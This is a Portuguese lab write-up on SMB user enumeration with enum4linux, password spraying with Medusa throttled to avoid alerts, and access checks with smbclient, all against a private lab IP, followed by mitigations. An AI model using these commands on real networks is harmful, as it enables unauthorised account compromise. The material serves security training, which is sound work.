# 05 — Cenário 3: Enumeração SMB + Password Spraying

**Contexto:** simulação de uma rede corporativa mal configurada. O **SMB** (Server Message Block) da Microsoft serve para compartilhar arquivos, pastas e impressoras e autenticar usuários; no Linux é implementado pelo **Samba**. É um recurso legítimo de comunicação interna, mas, mal configurado, vira vulnerabilidade crítica.

**Premissa do cenário:** já obtive acesso à rede interna (por phishing, acesso físico ou outro vetor) e descobri um servidor SMB ativo. Agora quero descobrir os usuários e testar senhas fracas **sem travar contas** — por isso uso **password spraying** (poucas senhas comuns contra muitos usuários). É silencioso e difícil de detectar; o contraponto é poder demorar.

## Passo 1 — Enumerar usuários com enum4linux
```bash
enum4linux -a 192.168.56.101 | tee enum4_output.txt
```
| Parte | Função |
|---|---|
| `-a` | Ativa **todas** as técnicas de enumeração |
| `192.168.56.101` | IP do alvo |
| `| tee enum4_output.txt` | Mostra na tela **e** grava em arquivo |

Para ler a saída (que é grande; pode dar aviso de arquivo binário):
```bash
less enum4_output.txt
```
Daí extraí a **lista de usuários** do sistema — os alvos do spraying.

## Passo 2 — Wordlists de SMB
A partir dos usuários enumerados:
- `wordlists/usuarios_smb.txt`
- `wordlists/senhas_smb.txt` (poucas senhas fracas e comuns)

## Passo 3 — Password spraying com Medusa
```bash
medusa -h 192.168.56.101 -U wordlists/usuarios_smb.txt -P wordlists/senhas_smb.txt \
  -M smbnt -t 2 -T 50
```
| Flag | Significado |
|---|---|
| `-M smbnt` | Módulo específico para ataques SMB |
| `-t 2` | 2 threads por host (devagar, para não disparar alertas) |
| `-T 50` | Até 50 hosts em paralelo (escala para redes maiores) |

**Resultado (meu lab):** **1 FOUND** (uma credencial válida).

> Preencha com o valor exato do seu print:
> - Usuário encontrado: `________`
> - Senha encontrada: `________`

## Passo 4 — Validar o acesso com smbclient
```bash
smbclient -L //192.168.56.101/ -U <usuario_encontrado>
# ou acessar um compartilhamento específico:
smbclient //192.168.56.101/tmp -U <usuario_encontrado>
```
Acesso confirmado ao compartilhamento.

## Vulnerabilidade e mitigação (resumo)
- **Causa raiz:** enumeração anônima de usuários (null session) + senhas fracas + SMB exposto.
- **Mitigação:** desabilitar null sessions, exigir SMB assinado, restringir SMB à rede interna/VPN, MFA, segmentar a rede. (Completo em `06-mitigacoes.md`.)
